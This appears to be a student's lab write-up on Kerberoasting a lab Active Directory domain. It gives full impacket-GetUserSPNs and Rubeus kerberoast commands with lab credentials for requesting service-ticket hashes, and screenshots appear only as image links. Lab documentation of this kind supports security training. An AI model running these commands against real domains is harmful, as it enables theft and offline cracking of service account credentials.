listed using `impacket-GetUserSPNs ws08.local/student01:ChamplainWaze! -dc-ip 192.168.77.53`:
<img width="1274" height="265" alt="image" src="https://github.com/user-attachments/assets/5f00b3b3-95ae-4871-8ec3-fd909a614bf0" />

trying to get hash using `impacket-GetUserSPNs ws08.local/student01:ChamplainWaze! -dc-ip 192.168.77.53 -request -outputfile /tmp/tgs.txt`:
<img width="1279" height="360" alt="image" src="https://github.com/user-attachments/assets/8e3b81f4-f8ea-4c6f-a762-10c68f8ff77d" />

pivoted to rubeus which worked, `C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap
C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap`:

<img width="2556" height="1196" alt="image" src="https://github.com/user-attachments/assets/a7d5a639-fb72-4b1e-95f7-1a6c30fad98f" />
